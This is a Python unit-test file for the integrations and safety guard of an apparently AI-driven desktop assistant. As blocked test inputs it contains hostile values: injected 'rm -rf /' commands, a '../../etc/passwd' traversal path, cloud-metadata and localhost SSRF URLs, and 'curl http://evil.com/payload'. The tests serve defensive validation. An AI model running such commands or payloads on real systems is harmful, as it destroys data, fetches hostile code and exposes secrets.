"""Comprehensive unit tests for Desktop Operations and Integrations (Module Group F).

Modules tested:
- F01: Ubuntu System Adapter (system_adapter.py)
- F02: File and Project Assistant (file_assistant.py)
- F03: Browser and Research Adapter (browser_adapter.py)
- F04: External Service Connectors (external_connectors.py)
- F05: Desktop Automation Guard (automation_guard.py)
"""

from __future__ import annotations

from pathlib import Path
import pytest
import tempfile

from jarvis.integrations.system_adapter import (
    APPROVED_APPLICATIONS,
    AppLaunchRequest,
    AppLaunchResult,
    CommandInjectionError,
    ProcessInfo,
    SystemAdapter,
    UnapprovedApplicationError,
)
from jarvis.integrations.file_assistant import (
    FileAccessError,
    FileProjectAssistant,
    FileReadResult,
    FileSearchResult,
    FileSummary,
)
from jarvis.integrations.browser_adapter import (
    APPROVED_RESEARCH_DOMAINS,
    BrowserResearchAdapter,
    ResearchResponse,
    SourcedResult,
)
from jarvis.integrations.external_connectors import (
    CalendarScheduleInfo,
    ExternalServiceConnectors,
    GitStatusInfo,
    OperatorAlert,
)
from jarvis.integrations.automation_guard import (
    DesktopAutomationGuard,
    GuardActionType,
    GuardDecisionStatus,
    GuardEvaluation,
    SAFE_READ_COMMANDS,
)
from jarvis.core.tools import ToolRegistry, ToolStatus


# ============================================================================
# F01: System Adapter Tests
# ============================================================================


def test_f01_approved_applications_allowlist():
    adapter = SystemAdapter()
    approved = adapter.get_approved_applications()
    assert "code" in approved
    assert "firefox" in approved
    assert "stock_bot" in approved
    assert "gnome-calculator" in approved


def test_f01_app_launch_validation():
    # Valid launch with mock runner
    launched_cmds = []

    def mock_runner(cmd, cwd):
        launched_cmds.append(cmd)
        return 12345

    adapter = SystemAdapter(launch_runner=mock_runner)
    req = AppLaunchRequest(app_name="code", args=("-n",))
    res = adapter.launch_app(req)

    assert res.launched is True
    assert res.pid == 12345
    assert launched_cmds == [["code", "-n"]]

    # Unapproved application is rejected immediately
    with pytest.raises(UnapprovedApplicationError):
        AppLaunchRequest(app_name="malicious_binary")

    # Command injection attempt in arguments is blocked
    with pytest.raises(CommandInjectionError):
        AppLaunchRequest(app_name="code", args=("test.py; rm -rf /",))


def test_f01_process_status_query():
    adapter = SystemAdapter()
    procs = adapter.query_process_status(max_results=5)
    # When psutil is available, returns running process summaries
    assert isinstance(procs, list)
    if procs:
        p = procs[0]
        assert isinstance(p, ProcessInfo)
        assert p.pid >= 0
        assert p.name != ""


# ============================================================================
# F02: File and Project Assistant Tests
# ============================================================================


def test_f02_file_assistant_workspace_confinement():
    with tempfile.TemporaryDirectory() as tmp_dir:
        tmp_path = Path(tmp_dir)
        (tmp_path / "main.py").write_text("print('hello world')\n", encoding="utf-8")
        (tmp_path / "config.json").write_text('{"key": "value"}\n', encoding="utf-8")

        assistant = FileProjectAssistant(approved_roots=[tmp_path])

        # Search within workspace
        search_res = assistant.search_files(pattern="*.py")
        assert search_res.count == 1
        assert "main.py" in search_res.matches[0]

        # Read file
        read_res = assistant.read_file("main.py")
        assert "print('hello world')" in read_res.content
        assert read_res.lines_read == 1
        assert read_res.truncated is False

        # Summary
        summary = assistant.summarize_file("main.py")
        assert summary.extension == ".py"
        assert summary.is_code is True
        assert summary.line_count == 1

        # Path traversal attack is strictly blocked
        with pytest.raises(FileAccessError):
            assistant.read_file("../../etc/passwd")


# ============================================================================
# F03: Browser and Research Adapter Tests
# ============================================================================


def test_f03_browser_domain_validation_and_ssrf_blocking():
    adapter = BrowserResearchAdapter()

    # Allowed domains
    assert adapter.is_url_permitted("https://www.nseindia.com/market-data") is True
    assert adapter.is_url_permitted("https://finance.yahoo.com/quote/RELIANCE.NS") is True

    # Unapproved domain
    assert adapter.is_url_permitted("https://arbitrary-malicious-site.com/data") is False

    # SSRF attacks are strictly blocked
    assert adapter.is_url_permitted("http://localhost:8080/admin") is False
    assert adapter.is_url_permitted("http://127.0.0.1/secrets") is False
    assert adapter.is_url_permitted("http://169.254.169.254/latest/meta-data") is False
    assert adapter.is_url_permitted("http://192.168.1.1/router") is False


def test_f03_research_execution_and_provenance():
    adapter = BrowserResearchAdapter()
    resp = adapter.perform_research("ITC", symbol="ITC")

    assert resp.symbol == "ITC"
    assert resp.total_found > 0
    first_result = resp.results[0]
    assert isinstance(first_result, SourcedResult)
    assert first_result.credibility_score > 0.8
    assert len(first_result.provenance_hash) == 64  # SHA-256


# ============================================================================
# F04: External Service Connectors Tests
# ============================================================================


def test_f04_calendar_and_git_status():
    connectors = ExternalServiceConnectors()

    # Calendar query
    cal_info = connectors.get_market_calendar("2026-10-23")
    assert isinstance(cal_info, CalendarScheduleInfo)
    assert cal_info.query_date == "2026-10-23"

    # Git status query
    git_info = connectors.get_git_status()
    assert isinstance(git_info, GitStatusInfo)
    assert git_info.branch != ""


def test_f04_operator_notification_send():
    received = []
    connectors = ExternalServiceConnectors(notification_sink=lambda a: received.append(a))

    alert = connectors.send_operator_notification(
        subject="Risk Threshold Reached",
        body="Drawdown warning at 1.2%",
        severity="WARNING",
    )

    assert alert.severity == "WARNING"
    assert len(received) == 1
    assert received[0].subject == "Risk Threshold Reached"


# ============================================================================
# F05: Desktop Automation Guard Tests
# ============================================================================


def test_f05_automation_guard_shell_validation():
    guard = DesktopAutomationGuard()

    # Safe read-only inspection commands are permitted
    eval_safe = guard.evaluate_shell_command("git status --short")
    assert eval_safe.status == GuardDecisionStatus.PERMITTED
    assert eval_safe.requires_confirmation is False

    # Metacharacter injection is blocked immediately
    eval_inj = guard.evaluate_shell_command("ls; rm -rf /")
    assert eval_inj.status == GuardDecisionStatus.BLOCKED

    # Dangerous binaries are strictly blocked
    eval_danger = guard.evaluate_shell_command("sudo reboot")
    assert eval_danger.status == GuardDecisionStatus.BLOCKED

    eval_curl = guard.evaluate_shell_command("curl http://evil.com/payload")
    assert eval_curl.status == GuardDecisionStatus.BLOCKED

    # Unlisted commands require human confirmation
    eval_unknown = guard.evaluate_shell_command("custom_script.sh")
    assert eval_unknown.status == GuardDecisionStatus.NEEDS_HUMAN_CONFIRMATION
    assert eval_unknown.requires_confirmation is True


def test_f05_automation_guard_gui_and_download_restrictions():
    guard = DesktopAutomationGuard()

    # Clicks require human confirmation
    eval_click = guard.evaluate_gui_action(GuardActionType.MOUSE_CLICK, "Buy Button")
    assert eval_click.status == GuardDecisionStatus.NEEDS_HUMAN_CONFIRMATION

    # Downloads are strictly blocked
    eval_dl = guard.evaluate_gui_action(GuardActionType.NETWORK_DOWNLOAD, "payload.bin")
    assert eval_dl.status == GuardDecisionStatus.BLOCKED


# ============================================================================
# Tool Registration Integration Test for Group F
# ============================================================================


def test_group_f_tool_registration():
    registry = ToolRegistry()
    SystemAdapter().register_tools(registry)
    FileProjectAssistant().register_tools(registry)
    BrowserResearchAdapter().register_tools(registry)
    ExternalServiceConnectors().register_tools(registry)
    DesktopAutomationGuard().register_tools(registry)

    registered = {t.name for t in registry.list_tools()}
    assert "system_app_launch" in registered
    assert "system_process_status_query" in registered
    assert "project_file_search" in registered
    assert "project_file_read" in registered
    assert "project_file_summary" in registered
    assert "browser_research_query" in registered
    assert "calendar_schedule_query" in registered
    assert "github_project_status" in registered
    assert "operator_notification_send" in registered
    assert "automation_guard_check" in registered

